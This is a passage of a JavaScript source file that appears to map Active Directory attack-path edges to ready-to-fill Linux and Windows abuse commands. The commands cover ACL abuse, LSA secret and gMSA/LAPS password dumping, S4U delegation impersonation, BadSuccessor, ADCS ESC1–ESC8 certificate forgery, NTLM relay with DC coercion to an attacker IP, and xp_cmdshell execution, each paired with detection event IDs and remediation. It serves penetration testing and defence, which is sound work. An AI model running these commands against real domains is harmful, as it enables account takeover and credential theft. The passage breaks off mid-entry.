        `\n# Cleanup: ${GIVE_BACK}\n${ownerWindows(ctx, "<original_owner>")}`),
    opsec: "Emits Event ID 5136 / 4670 when nTSecurityDescriptor Owner changes. High-severity alert on Tier-0 groups, GPOs, or templates.",
    remediation: "Restore Tier-0 owner (Domain Admins / Enterprise Admins) and remove WriteOwner ACE from non-privileged principals.",
    references: ["BloodHound CE Edge: WriteOwner"]
  },

  Owns: {
    category: "ACL Abuse",
    mitre: "T1222.001 (Implicit Owner DACL Control)",
    summary: "Principal already owns the target AD object, granting implicit READ_CONTROL and WRITE_DAC rights to modify its permissions regardless of explicit deny ACEs.",
    linuxAbuse: (ctx) => grantLinux(ctx, "An owner may always change the DACL: give yourself the rights you need"),
    windowsAbuse: (ctx) => grantWindows(ctx, "An owner may always change the DACL: give yourself the rights you need (PowerView)"),
    opsec: "DACL update triggers Event ID 5136 / 4670.",
    remediation: "Reassign object owner to Domain Admins or Enterprise Admins.",
    references: ["BloodHound CE Edge: Owns"]
  },

  GenericWrite: {
    category: "ACL Abuse",
    mitre: "T1098 (Account Manipulation: Additional Cloud/Shadow/SPN Credentials)",
    summary: "Permits modifying non-protected attributes such as msDS-KeyCredentialLink (Shadow Credentials), servicePrincipalName (Targeted Kerberoasting), or RBCD.",
    linuxAbuse: (ctx) => writeAccessLinux(ctx),
    windowsAbuse: (ctx) => writeAccessWindows(ctx),
    opsec: "Triggers Event ID 5136 recording exact attribute writes (msDS-KeyCredentialLink, servicePrincipalName, or RBCD).",
    remediation: "Remove GenericWrite ACE from non-Tier-0 accounts and audit attribute write delegations.",
    references: ["BloodHound CE Edge: GenericWrite"]
  },

  ForceChangePassword: {
    category: "ACL Abuse",
    mitre: "T1098 (Password Reset)",
    summary: "Permits resetting the target account password without knowing its existing password, granting immediate account takeover.",
    linuxAbuse: (ctx) => resetLinux(ctx),
    windowsAbuse: (ctx) => resetWindows(ctx),
    opsec: "Loud on active user accounts (invalidates current password & sessions). Triggers Event ID 4724 (Attempt to reset an account's password).",
    remediation: "Remove User-Force-Change-Password extended right from non-Tier-0 or non-helpdesk principals.",
    references: ["BloodHound CE Edge: ForceChangePassword"]
  },

  AddMember: {
    category: "ACL Abuse",
    mitre: "T1098 (Security Group Membership Manipulation)",
    summary: "Permits adding principals into the target security group, inheriting all group ACLs and Tier-0 memberships.",
    linuxAbuse: (ctx) => memberLinux(ctx),
    windowsAbuse: (ctx) => memberWindows(ctx),
    opsec: "Logs Event ID 4728 (Global), 4732 (Local), or 4756 (Universal) + Event ID 5136 on member attribute.",
    remediation: "Remove WriteProperty(member) ACE on privileged or nested Tier-0 groups.",
    references: ["BloodHound CE Edge: AddMember"]
  },

  AddKeyCredentialLink: {
    category: "ACL Abuse",
    mitre: "T1098.005 (Device / KeyCredentialLink Registration)",
    summary: "Allows writing an X.509 certificate public key to msDS-KeyCredentialLink to authenticate via Kerberos PKINIT and extract the NT hash without changing the password.",
    linuxAbuse: (ctx) => shadowLinux(ctx),
    windowsAbuse: (ctx) => shadowWindows(ctx),
    opsec: "Preserves the user's password (stealthy), but logs Event ID 5136 on msDS-KeyCredentialLink and Event ID 4768 PKINIT TGT issuance.",
    remediation: "Remove WriteProperty(msDS-KeyCredentialLink) ACE from non-Tier-0 accounts.",
    references: ["BloodHound CE Edge: AddKeyCredentialLink", "MITRE ATT&CK T1098.005"]
  },

  WriteSPN: {
    category: "ACL Abuse",
    mitre: "T1558.003 (Targeted Kerberoasting)",
    summary: "Permits writing servicePrincipalName onto a user account, making it Kerberoastable to extract an offline-crackable TGS hash.",
    linuxAbuse: (ctx) => kerberoastLinux(ctx),
    windowsAbuse: (ctx) => kerberoastWindows(ctx),
    opsec: "Triggers Event ID 5136 (servicePrincipalName modified) + Event ID 4769 (TGS service ticket request).",
    remediation: "Remove WriteProperty(servicePrincipalName) ACE and enforce AES-only Kerberos + 25+ char service passwords.",
    references: ["BloodHound CE Edge: WriteSPN", "MITRE ATT&CK T1558.003"]
  },

  DumpSMSAPassword: {
    category: "Credential Access",
    mitre: "T1003.004 (OS Credential Dumping: LSA Secrets)",
    summary: "A standalone managed service account is installed on this computer, which keeps the account's password in its LSA secrets. A local administrator on the computer can read it.",
    linuxAbuse: ({ srcName, tgtName, dom, tgtDom }) => {
      const host = stripDomain(srcName);
      return `# As a local administrator on ${host}: the password is the LSA secret named _SC_{262E99C9-6160-4871-ACEC-4E61736B6F21}_ and the account\n` +
        `impacket-secretsdump '${dom}/<admin>:<pass>@${host}'\n` +
        `# Turn the hex password into its NT hash\n` +
        `python3 -c "import sys; from Cryptodome.Hash import MD4; print(MD4.new(bytes.fromhex(sys.argv[1])).hexdigest())" <password_hex>\n` +
        `# Log in as the service account with that hash\n` +
        `impacket-getTGT -hashes ':<nt_hash>' -dc-ip <dc_ip> '${tgtDom}/${computerSam(tgtName)}'`;
    },
    windowsAbuse: ({ tgtName, tgtDom: dom }) =>
      `# As SYSTEM on the host (in Mimikatz)\nprivilege::debug\ntoken::elevate\nlsadump::secrets\n` +
      `# Or save the two registry hives on the host\n` +
      `reg save HKLM\\SYSTEM SYSTEM.hiv\nreg save HKLM\\SECURITY SECURITY.hiv\n` +
      `# And read them with Mimikatz on your own machine\n` +
      `lsadump::secrets /system:SYSTEM.hiv /security:SECURITY.hiv\n` +
      `# Log in as the service account with the NT hash (MD4) of that password\n` +
      `Rubeus.exe asktgt /user:${computerSam(tgtName)} /rc4:<nt_hash> /domain:${dom} /ptt`,
    opsec: "Reads the SECURITY and SYSTEM registry hives (Event ID 4656 when auditing is on); EDR commonly alerts on it.",
    remediation: "Replace the standalone MSA with a gMSA, and remove rights it does not need outside this host.",
    references: ["BloodHound CE Edge: DumpSMSAPassword"]
  },

  ReadGMSAPassword: {
    category: "Credential Access",
    mitre: "T1558 / T1003 (gMSA Managed Password Retrieval)",
    summary: "Controlling principal is listed in PrincipalsAllowedToRetrieveManagedPassword and can read the gMSA NT hash directly over LDAP/LDAPS.",
    linuxAbuse: (ctx) => {
      const { srcSam, tgtName, dom, tgtDom, dc } = ctx;
      return `# Read gMSA managed password hashes via NetExec\n` +
        `nxc ldap ${dc}${nxcDomain(ctx)} -u '${srcSam}' -p '<pass>' --gmsa\n` +
        `# Or with gMSADumper\n` +
        `gMSADumper.py -u '${srcSam}' -p '<pass>' -d ${dom} -l ${dc}\n` +
        `# Or with bloodyAD\n` +
        `${login(ctx)} get object '${computerSam(tgtName)}' --attr msDS-ManagedPassword\n` +
        `# Log in as the gMSA with its NT hash\n` +
        `impacket-getTGT -hashes ':<gmsa_nt>' -dc-ip <dc_ip> '${tgtDom}/${computerSam(tgtName)}'`;
    },
    windowsAbuse: ({ tgtName, tgtDom: dom }) => {
      const name = samFromPrincipal(tgtName).replace(/\$$/, "");
      return `# Read the password as an account that may, and get its hashes (the old and the current one)\n` +
        `GMSAPasswordReader.exe --accountname '${name}'\n` +
        `# Or read the raw password blob with the AD module\n` +
        `Get-ADServiceAccount -Identity '${name}' -Properties msDS-ManagedPassword\n` +
        `# Log in as the gMSA with its NT hash\n` +
        `Rubeus.exe asktgt /user:${computerSam(tgtName)} /rc4:<gmsa_nt> /domain:${dom} /ptt`;
    },
    opsec: "Triggers LDAP read of msDS-ManagedPassword over LDAPS/sealed LDAP from the authorized computer or principal.",
    remediation: "Restrict msDS-GroupMSAMembership strictly to minimal Tier-0/service hosts that require the account.",
    references: ["BloodHound CE Edge: ReadGMSAPassword"]
  },

  BadSuccessor: {
    category: "Privilege Escalation",
    mitre: "T1098 / T1558 (dMSA Migration Abuse, BadSuccessor)",
    summary: "From a principal: it can create a delegated managed service account (dMSA) in an OU, or rewrite an existing dMSA, while a Windows Server 2025 DC is not confirmed patched for CVE-2025-53779 and a KDS root key exists, so the dMSA can inherit any account's privileges. From a dMSA: its msDS-ManagedAccountPrecededByLink names this account and the link is honoured, so the dMSA's tickets carry this account's privileges.",
    linuxAbuse: ({ srcSam, srcKind, tgtKind, dom, dc }) => linkedDMSA(srcKind, tgtKind)
      ? `# ${srcSam} is already linked to this account. Its ticket is all that is needed: see the Rubeus step on the Windows tab`
      : `# With Impacket (v0.13+): create a dMSA in the writable OU and link it to the target (msDS-ManagedAccountPrecededByLink, msDS-DelegatedMSAState=2). The PAC of its tickets carries the target's groups\n` +
      `impacket-badsuccessor -action add -dmsa-name kad_dmsa -target-account '<target_sam>' -target-ou '<OU DN>' -dc-host ${dc} '${dom}/${srcSam}:<pass>'\n` +
      `# Cleanup: delete the dMSA (as an admin, if this account may not)\n` +
      `impacket-badsuccessor -action delete -dmsa-name kad_dmsa -target-ou '<OU DN>' -dc-host ${dc} '${dom}/${srcSam}:<pass>'`,
    windowsAbuse: ({ srcSam, srcKind, tgtKind, tgtDom: dom }) => linkedDMSA(srcKind, tgtKind)
      ? `# The link to this account is already there: ask for the dMSA's ticket, with the TGT of an account that may read its password\n` +
        `Rubeus.exe asktgs /targetuser:${srcSam} /service:krbtgt/${dom} /dmsa /opsec /ptt /nowrap /ticket:<tgt_of_a_password_reader>`
      : `# Create a dMSA, link the target account, and request a dMSA service ticket\n` +
      `New-ADServiceAccount -Name kad_dmsa -DNSHostName kad_dmsa.${dom} -CreateDelegatedServiceAccount -Path '<OU DN>'\n` +
      `Set-ADServiceAccount kad_dmsa -Replace @{'msDS-ManagedAccountPrecededByLink'='<target DN>';'msDS-DelegatedMSAState'=2}\n` +
      `Rubeus.exe asktgs /targetuser:kad_dmsa$ /service:krbtgt/${dom} /dmsa /opsec /ptt /nowrap /ticket:<TGT>\n` +
      `# Cleanup: delete the dMSA (as an admin, if this account may not)\n` +
      `Remove-ADObject -Identity 'CN=kad_dmsa,<OU DN>' -Confirm:$false`,
    opsec: "dMSA creation (Event ID 5137) and attribute changes (Event ID 5136 on msDS-ManagedAccountPrecededByLink / msDS-DelegatedMSAState), then a TGS for the dMSA (Event ID 4769).",
    remediation: "Patch every Windows Server 2025 DC (CVE-2025-53779), remove CreateChild/control rights on OUs from non-Tier-0 principals, and delete rogue dMSAs.",
    references: ["Akamai: BadSuccessor (2025)", "Akamai: BadSuccessor patch analysis (CVE-2025-53779)", "SpecterOps: Understanding and mitigating BadSuccessor"]
  },

  ReadLAPSPassword: {
    category: "Credential Access",
    mitre: "T1555 (LAPS Cleartext Password Read)",
    summary: "Principal holds control rights over ms-Mcs-AdmPwd or msLAPS-Password on the target computer, exposing local Administrator credentials.",
    linuxAbuse: (ctx) => lapsLinux(ctx),
    windowsAbuse: (ctx) => lapsWindows(ctx),
    opsec: "Triggers Event ID 4662 on ms-Mcs-AdmPwd read (when SACL auditing is configured).",
    remediation: "Enable Windows LAPS encryption (AD-backed) and restrict LAPS read ACEs strictly to authorized Tier-specific support groups.",
    references: ["BloodHound CE Edge: ReadLAPSPassword"]
  },

  AllowedToDelegate: {
    category: "Delegation",
    mitre: "T1558 / T1134.001 (S4U2Self / S4U2Proxy Constrained Delegation)",
    summary: "Principal is trusted for Kerberos Constrained Delegation (msDS-AllowedToDelegateTo) and can request service tickets impersonating Administrator to delegated services.",
    linuxAbuse: ({ srcSam, tgtName, dom }) => {
      const host = stripDomain(tgtName);
      return `# Request an S4U service ticket impersonating Administrator\n` +
        `impacket-getST -spn 'cifs/${host}' -impersonate Administrator -dc-ip <dc_ip> '${dom}/${srcSam}:<pass>'\n` +
        `# Or, when another service on the host is the one allowed (such as http), ask for that and swap the name in the ticket\n` +
        `impacket-getST -spn '<allowed_spn>' -altservice 'cifs/${host}' -impersonate Administrator -dc-ip <dc_ip> '${dom}/${srcSam}:<pass>'\n` +
        useTicketLinux(host, dom);
    },
    windowsAbuse: ({ srcSam, tgtName, dom }) => {
      const host = stripDomain(tgtName);
      return `# Turn the account's password into keys, if you do not have its hash\n` +
        `Rubeus.exe hash /password:<pass> /user:${srcSam} /domain:${dom}\n` +
        `# Request an S4U service ticket via Rubeus\n` +
        `Rubeus.exe s4u /user:${srcSam} /rc4:<nt_hash> /impersonateuser:Administrator /msdsspn:cifs/${host} /ptt\n` +
        `# Or, when another service on the host is the one allowed (such as http), ask for that and swap the name in the ticket\n` +
        `Rubeus.exe s4u /user:${srcSam} /rc4:<nt_hash> /impersonateuser:Administrator /msdsspn:<allowed_spn> /altservice:cifs /ptt`;
    },
    opsec: "Generates Event ID 4769 S4U2Proxy service ticket requests impersonating Domain Admin from non-standard hosts.",
    remediation: "Remove unnecessary constrained delegation SPNs and set 'Account is sensitive and cannot be delegated' on all Tier-0 principals.",
    references: ["BloodHound CE Edge: AllowedToDelegate"]
  },

  AllowedToAct: {
    category: "Delegation",
    mitre: "T1558 (Resource-Based Constrained Delegation)",
    summary: "Account is authorized in target computer's msDS-AllowedToActOnBehalfOfOtherIdentity attribute to perform S4U2Self + S4U2Proxy impersonation against the host.",
    linuxAbuse: ({ srcSam, tgtName, dom }) =>
      `# Impersonate Administrator via S4U2Self + S4U2Proxy (RBCD)\n` +
      `impacket-getST -spn 'cifs/${stripDomain(tgtName)}' -impersonate Administrator -dc-ip <dc_ip> '${dom}/${srcSam}:<pass>'\n` +
      useTicketLinux(stripDomain(tgtName), dom),
    windowsAbuse: ({ srcSam, tgtName, dom }) =>
      `# Turn the account's password into keys, if you do not have its hash\n` +
      `Rubeus.exe hash /password:<pass> /user:${srcSam} /domain:${dom}\n` +
      `# Request an S4U service ticket via Rubeus\n` +
      `Rubeus.exe s4u /user:${srcSam} /rc4:<nt_hash> /impersonateuser:Administrator /msdsspn:cifs/${stripDomain(tgtName)} /ptt`,
    opsec: "Triggers Event ID 4769 S4U2Proxy ticket issuance for target computer SPN.",
    remediation: "Clear unauthorized principals from msDS-AllowedToActOnBehalfOfOtherIdentity and set ms-DS-MachineAccountQuota = 0.",
    references: ["BloodHound CE Edge: AllowedToAct"]
  },

  ESC1: {
    category: "ADCS",
    mitre: "T1649 (Steal or Forge Authentication Certificates - ESC1)",
    summary: "Template sets EnrolleeSuppliesSubject, requires no manager approval, and permits low-privilege enrollment with Client Authentication EKU, allowing arbitrary SAN impersonation.",
    linuxAbuse: ({ srcSam, srcName, tgtName, dom, tgtDom }) => {
      const tpl = stripDomain(srcName);
      const ca = stripDomain(tgtName);
      return `# Needs Enroll right on '${tpl}'; mint an Administrator certificate at '${ca}'\n` +
        `certipy req -u '${srcSam}@${dom}' -p '<pass>' -dc-ip <dc_ip> -ca '${ca}' -template '${tpl}' -upn 'administrator@${tgtDom}' -sid '<administrator_sid>'\n` +
        `# Authenticate with the issued certificate to obtain TGT & NT hash\n` +
        `certipy auth -pfx administrator.pfx -dc-ip <dc_ip>`;
    },
    windowsAbuse: ({ srcName, tgtName, tgtDom: dom }) => {
      const tpl = stripDomain(srcName);
      const ca = stripDomain(tgtName);
      return `# Request a certificate with an Administrator SAN from '${ca}' (Certify 2.0)\n` +
        `Certify.exe request --ca '<ca_fqdn>\\${ca}' --template '${tpl}' --upn administrator --sid <administrator_sid>\n` +
        pfxLoginWindows("administrator", dom);
    },
    opsec: "Logs Event ID 4886 & 4887 on the Enterprise CA with explicit SAN, followed by Event ID 4768 PKINIT TGT.",
    remediation: "Disable CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT on template or enable CT_FLAG_PEND_ALL_REQUESTS (CA Manager Approval).",
    references: ["SpecterOps Certified Pre-Owned: ESC1", "MITRE ATT&CK T1649"]
  },

  ESC2: {
    category: "ADCS",
    mitre: "T1649 (Any Purpose / SubCA EKU Template - ESC2)",
    summary: "Template defines Any Purpose EKU (2.5.29.37.0) or no EKU without manager approval, allowing certificates valid for client auth or code signing / subordinate CA issuance.",
    linuxAbuse: ({ srcSam, srcName, tgtName, dom, tgtDom }) => {
      const tpl = stripDomain(srcName);
      const ca = stripDomain(tgtName);
      return `# Needs Enroll right on '${tpl}'; get an Any Purpose certificate at '${ca}'\n` +
        `certipy req -u '${srcSam}@${dom}' -p '<pass>' -dc-ip <dc_ip> -ca '${ca}' -template '${tpl}'\n` +
        `# Any Purpose covers the enrollment agent use, so enroll on behalf of Administrator with it\n` +
        `certipy req -u '${srcSam}@${dom}' -p '<pass>' -dc-ip <dc_ip> -ca '${ca}' -template User -on-behalf-of '<NETBIOS>\\administrator' -pfx '<any_purpose>.pfx'\n` +
        `# Authenticate with the issued certificate\n` +
        `certipy auth -pfx administrator.pfx -dc-ip <dc_ip>`;
    },
    windowsAbuse: ({ srcName, tgtName, tgtDom: dom }) => {
      const tpl = stripDomain(srcName);
      const ca = stripDomain(tgtName);
      return `# Step 1: Request an Any Purpose certificate from '${ca}' (Certify 2.0) and save the PFX it prints\n` +
        `Certify.exe request --ca '<ca_fqdn>\\${ca}' --template '${tpl}'\n` +
        `# Step 2: Any Purpose covers the enrollment agent use, so enroll on behalf of Administrator\n` +
        `Certify.exe request-agent --ca '<ca_fqdn>\\${ca}' --template User --target administrator --agent-pfx <agent_pfx>\n` +
        pfxLoginWindows("administrator", dom);
    },
    opsec: "Logs CA issuance Event IDs 4886 / 4887 for an Any Purpose template.",
    remediation: "Replace Any Purpose / empty EKU with explicit least-privilege EKUs and enable CA Manager Approval if broad enrollment exists.",
    references: ["SpecterOps Certified Pre-Owned: ESC2", "MITRE ATT&CK T1649"]
  },

  ESC3: {
    category: "ADCS",
    mitre: "T1649 (Certificate Request Agent EKU - ESC3)",
    summary: "Template grants Certificate Request Agent EKU (1.3.6.1.4.1.311.20.2.1), enabling an enrolled agent certificate to request User/Admin auth certificates on behalf of other principals.",
    linuxAbuse: ({ srcSam, srcName, tgtName, dom, tgtDom }) => {
      const tpl = stripDomain(srcName);
      const ca = stripDomain(tgtName);
      return `# Step 1: Request Enrollment Agent certificate on '${tpl}' at '${ca}'\n` +
        `certipy req -u '${srcSam}@${dom}' -p '<pass>' -dc-ip <dc_ip> -ca '${ca}' -template '${tpl}'\n` +
        `# Step 2: Enroll on behalf of Administrator\n` +
        `certipy req -u '${srcSam}@${dom}' -p '<pass>' -dc-ip <dc_ip> -ca '${ca}' -template User -on-behalf-of '<NETBIOS>\\administrator' -pfx '<agent>.pfx'\n` +
        `# Step 3: Authenticate with the issued Administrator certificate\n` +
        `certipy auth -pfx administrator.pfx -dc-ip <dc_ip>`;
    },
    windowsAbuse: ({ srcName, tgtName, tgtDom: dom }) => {
      const tpl = stripDomain(srcName);
      const ca = stripDomain(tgtName);
      return `# Step 1: Request an enrollment agent certificate on '${tpl}' (Certify 2.0) and save the PFX it prints\n` +
        `Certify.exe request --ca '<ca_fqdn>\\${ca}' --template '${tpl}'\n` +
        `# Step 2: Enroll on behalf of Administrator\n` +
        `Certify.exe request-agent --ca '<ca_fqdn>\\${ca}' --template User --target administrator --agent-pfx <agent_pfx>\n` +
        pfxLoginWindows("administrator", dom);
    },
    opsec: "Logs Certificate Request Agent issuance followed by On-Behalf-Of (OBO) enrollment in CA Event IDs 4886/4887.",
    remediation: "Restrict Certificate Request Agent templates to trusted enrollment servers or require CA Manager Approval + Issuance Requirements.",
    references: ["SpecterOps Certified Pre-Owned: ESC3", "MITRE ATT&CK T1649"]
  },

  ESC4: {
    category: "ADCS",
    mitre: "T1649 (Vulnerable Certificate Template ACL - ESC4)",
    summary: "Non-Tier-0 principal holds WriteDacl, WriteOwner, or WriteProperty over the certificate template and can temporarily alter flags into an ESC1 template.",
    linuxAbuse: ({ srcSam, tplName: tpl, tgtName, dom, tgtDom }) => {
      const ca = stripDomain(tgtName);
      return `# Step 1: Back up & convert '${tpl}' into ESC1\n` +
        `certipy template -u '${srcSam}@${dom}' -p '<pass>' -dc-ip <dc_ip> -template '${tpl}' -write-default-configuration\n` +
        `# Step 2: Request Administrator cert at '${ca}'\n` +
        `certipy req -u '${srcSam}@${dom}' -p '<pass>' -dc-ip <dc_ip> -ca '${ca}' -template '${tpl}' -upn 'administrator@${tgtDom}' -sid '<administrator_sid>'\n` +
        `# Step 3: Authenticate with the issued certificate\n` +
        `certipy auth -pfx administrator.pfx -dc-ip <dc_ip>\n` +
        `# Cleanup: restore original template configuration\n` +
        `certipy template -u '${srcSam}@${dom}' -p '<pass>' -dc-ip <dc_ip> -template '${tpl}' -write-configuration '${tpl}.json'`;
    },
    windowsAbuse: ({ tplName, tgtName, tgtDom: dom }) => esc4Windows(tplName, stripDomain(tgtName), dom),
    opsec: "Triggers Event ID 5136 inside CN=Certificate Templates,CN=Public Key Services,CN=Configuration.",
    remediation: "Remove non-Tier-0 write ACEs from Certificate Template objects.",
    references: ["SpecterOps Certified Pre-Owned: ESC4", "MITRE ATT&CK T1649"]
  },

  ESC6: {
    category: "ADCS",
    mitre: "T1649 (EDITF_ATTRIBUTESUBJECTALTNAME2 on CA - ESC6)",
    summary: "Enterprise CA enforces EDITF_ATTRIBUTESUBJECTALTNAME2, allowing requesters on any auth-enabled template to supply an arbitrary SAN.",
    linuxAbuse: ({ srcSam, tgtName, dom, tgtDom }) =>
      `# Request a User certificate with an Administrator SAN\n` +
      `certipy req -u '${srcSam}@${dom}' -p '<pass>' -dc-ip <dc_ip> -ca '${stripDomain(tgtName)}' -template User -upn 'administrator@${tgtDom}' -sid '<administrator_sid>'\n` +
      `# Authenticate with the issued certificate\n` +
      `certipy auth -pfx administrator.pfx -dc-ip <dc_ip>`,
    windowsAbuse: ({ tgtName, tgtDom: dom }) =>
      `# Request a User certificate with an Administrator SAN (Certify 2.0)\n` +
      `Certify.exe request --ca '<ca_fqdn>\\${stripDomain(tgtName)}' --template User --upn administrator --sid-url <administrator_sid>\n` +
      pfxLoginWindows("administrator", dom),
    opsec: "CA request logs SAN extension (Event IDs 4886/4887) + PKINIT TGT (4768).",
    remediation: "Disable flag on CA: certutil -config - -setreg policy\\EditFlags -EDITF_ATTRIBUTESUBJECTALTNAME2 && net stop certsvc && net start certsvc",
    references: ["SpecterOps Certified Pre-Owned: ESC6", "MITRE ATT&CK T1649"]
  },

  ESC7: {
    category: "ADCS",
    mitre: "T1649 (Dangerous CA Permissions - ESC7)",
    summary: "Principal holds ManageCA or ManageCertificates privileges on the Enterprise CA, enabling EDITF_ATTRIBUTESUBJECTALTNAME2 toggling, SubCA template enabling, or approving pending requests.",
    linuxAbuse: ({ srcSam, tgtName, dom, tgtDom }) =>
      `# Step 1: Add yourself as a CA Officer. Certipy says so if you already are one\n` +
      `certipy ca -u '${srcSam}@${dom}' -p '<pass>' -dc-ip <dc_ip> -ca '${stripDomain(tgtName)}' -add-officer '${srcSam}'\n` +
      `# Step 2: Note whether the CA already offers the SubCA template\n` +
      `certipy ca -u '${srcSam}@${dom}' -p '<pass>' -dc-ip <dc_ip> -ca '${stripDomain(tgtName)}' -list-templates\n` +
      `# Step 3: Enable the SubCA template, unless it is in that list\n` +
      `certipy ca -u '${srcSam}@${dom}' -p '<pass>' -dc-ip <dc_ip> -ca '${stripDomain(tgtName)}' -enable-template SubCA\n` +
      `# Step 4: Request an Administrator certificate. The CA denies it: keep the request ID and the private key\n` +
      `certipy req -u '${srcSam}@${dom}' -p '<pass>' -dc-ip <dc_ip> -ca '${stripDomain(tgtName)}' -template SubCA -upn 'administrator@${tgtDom}' -sid '<administrator_sid>'\n` +
      `# Step 5: Issue the denied request, retrieve the certificate and log in\n` +
      `certipy ca -u '${srcSam}@${dom}' -p '<pass>' -dc-ip <dc_ip> -ca '${stripDomain(tgtName)}' -issue-request <request_id>\n` +
      `certipy req -u '${srcSam}@${dom}' -p '<pass>' -dc-ip <dc_ip> -ca '${stripDomain(tgtName)}' -retrieve <request_id>\n` +
      `certipy auth -pfx administrator.pfx -dc-ip <dc_ip>\n` +
      `# Cleanup: take SubCA off the CA again, only if it was not in the list before\n` +
      `certipy ca -u '${srcSam}@${dom}' -p '<pass>' -dc-ip <dc_ip> -ca '${stripDomain(tgtName)}' -disable-template SubCA\n` +
      `# Cleanup: remove the officer role, only if you did not have it before\n` +
      `certipy ca -u '${srcSam}@${dom}' -p '<pass>' -dc-ip <dc_ip> -ca '${stripDomain(tgtName)}' -remove-officer '${srcSam}'`,
    windowsAbuse: ({ tgtName, tgtDom: dom }) => {
      const ca = `'<ca_fqdn>\\${stripDomain(tgtName)}'`;
      return `# Step 1: With ManageCA, give yourself the officer role (Certify 2.0; the same command takes it away again)\n` +
        `Certify.exe manage-ca --ca ${ca} --officer <your_sid>\n` +
        `# Step 2: Publish the SubCA template, unless the CA already offers it\n` +
        `Certify.exe manage-ca --ca ${ca} --template SubCA\n` +
        `# Step 3: Request an Administrator certificate. The CA denies it: keep the request ID and the private key\n` +
        `Certify.exe request --ca ${ca} --template SubCA --upn administrator --sid <administrator_sid>\n` +
        `# Step 4: With ManageCertificates (officer), issue the denied request and download it\n` +
        `Certify.exe manage-ca --ca ${ca} --issue-id <request_id>\n` +
        `Certify.exe request-download --ca ${ca} --id <request_id> --private-key <private_key_base64>\n` +
        pfxLoginWindows("administrator", dom) + `\n` +
        `# Or turn on ESC6 instead (takes effect after the CA service restarts)\n` +
        `Certify.exe manage-ca --ca ${ca} --esc6\n` +
        `# Cleanup: run the officer and template commands again to undo them (only those you used)\n` +
        `Certify.exe manage-ca --ca ${ca} --officer <your_sid>\n` +
        `Certify.exe manage-ca --ca ${ca} --template SubCA\n` +
        `# Cleanup after ESC6: run it again to turn it off, then restart the CA service\n` +
        `Certify.exe manage-ca --ca ${ca} --esc6`;
    },
    opsec: "Triggers CA configuration change Event IDs 4890 / 4899 and high-risk officer role grants.",
    remediation: "Remove ManageCA and ManageCertificates permissions from non-Tier-0 CA Administrator groups.",
    references: ["SpecterOps Certified Pre-Owned: ESC7", "MITRE ATT&CK T1649"]
  },

  SQLAdmin: {
    category: "Privilege & Execution",
    mitre: "T1059 / T1021 (MSSQL Command Execution)",
    summary: "Principal holds sysadmin or administrative SQL privileges on the target database instance.",
    linuxAbuse: ({ srcSam, tgtName, dom, tgtDom }) =>
      `# Note whether the two options are on now (value_in_use 1)\n` +
      `impacket-mssqlclient '${dom}/${srcSam}:<pass>'@${stripDomain(tgtName)} -windows-auth -command "${SQL_STATE}"\n` +
      `# Enable xp_cmdshell and execute a command via MSSQL\n` +
      `impacket-mssqlclient '${dom}/${srcSam}:<pass>'@${stripDomain(tgtName)} -windows-auth -command enable_xp_cmdshell\n` +
      `impacket-mssqlclient '${dom}/${srcSam}:<pass>'@${stripDomain(tgtName)} -windows-auth -command "xp_cmdshell whoami"\n` +
      `# Or with NetExec, which puts the options back itself\n` +
      `nxc mssql ${stripDomain(tgtName)}${nxcDomain({ dom, tgtDom })} -u '${srcSam}' -p '<pass>' -x whoami\n` +
      `# Cleanup, if xp_cmdshell was off before: turn it off again. This hides the advanced options too, so turn those on again if they were on\n` +
      `impacket-mssqlclient '${dom}/${srcSam}:<pass>'@${stripDomain(tgtName)} -windows-auth -command disable_xp_cmdshell`,
    windowsAbuse: ({ tgtName }) =>
      `# Note whether the two options are on now (value_in_use 1)\n` +
      `Invoke-Sqlcmd -ServerInstance '${stripDomain(tgtName)}' -Query "${SQL_STATE}"\n` +
      `# Enable xp_cmdshell and execute a command via Invoke-Sqlcmd\n` +
      `Invoke-Sqlcmd -ServerInstance '${stripDomain(tgtName)}' -Query "EXEC sp_configure 'show advanced options', 1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE; EXEC xp_cmdshell 'whoami'"\n` +
      `# Cleanup, if xp_cmdshell was off before: turn it off again. This hides the advanced options too, so turn those on again if they were on\n` +
      `Invoke-Sqlcmd -ServerInstance '${stripDomain(tgtName)}' -Query "EXEC sp_configure 'xp_cmdshell', 0; RECONFIGURE; EXEC sp_configure 'show advanced options', 0; RECONFIGURE"`,
    opsec: "Modifying sp_configure xp_cmdshell logs SQL Server configuration change messages and spawns child cmd.exe under sqlservr.exe.",
    remediation: "Remove broad domain accounts/groups from SQL sysadmin role and run SQL services under isolated gMSA accounts.",
    references: ["BloodHound CE Edge: SQLAdmin"]
  },

  ESC8: {
    category: "ADCS",
    mitre: "T1557 / T1649 (NTLM Relay to ADCS Web Enrollment - ESC8)",
    summary: "CA HTTP Web Enrollment endpoint accepts NTLM authentication without Extended Protection for Authentication (EPA), permitting relayed Domain Controller coercion.",
    linuxAbuse: ({ tgtName, tgtDom: dom, dc }) =>
      `# Terminal 1: Start ADCS relay listener targeting CA '${stripDomain(tgtName)}' web enrollment\n` +
      `impacket-ntlmrelayx -t 'http://<ca_host>/certsrv/certfnsh.asp' -smb2support --adcs --template DomainController\n` +
      `# Terminal 2: Coerce Domain Controller authentication\n` +
      `nxc smb ${dc} -u '<user>' -p '<pass>' -M coerce_plus -o LISTENER=<attacker_ip>\n` +
      `# Step 3: Log in as the DC with the certificate the relay saved, and get its NT hash\n` +
      `certipy auth -pfx '<dc_name>.pfx' -dc-ip <dc_ip>\n` +
      `# Step 4: Dump the domain with that hash\n` +
      `impacket-secretsdump -hashes ':<dc_nt>' -just-dc-ntlm '${dom}/<dc_name$>@${dc}'`,
    windowsAbuse: () =>
      `# Relay coerced DC machine account NTLM auth toward CA HTTP /certsrv/certfnsh.asp\n` +
      `Relay coerced DC machine account NTLM auth toward CA HTTP /certsrv/certfnsh.asp.`,
    opsec: "Generates SMB/RPC coercion traffic (PetitPotam/PrinterBug) plus Event ID 4886 cert issued to DC$ machine account from relay host.",
    remediation: "Disable HTTP Web Enrollment or enforce HTTPS + Extended Protection for Authentication (EPA) on IIS.",
    references: ["SpecterOps Certified Pre-Owned: ESC8", "MITRE ATT&CK T1649"]
  },

  ESC13: {
    category: "ADCS",
    mitre: "T1649 (Issuance Policy Linked to Privileged Group - ESC13)",
    summary: "Certificate template defines a Client Authentication EKU with an Issuance Policy OID linked via msDS-OIDToGroupLink to a security group. Authenticating with the issued certificate grants that group's privileges in the Kerberos TGT.",
    linuxAbuse: ({ srcName, tgtName, dom }) => {
      const tpl = stripDomain(srcName);
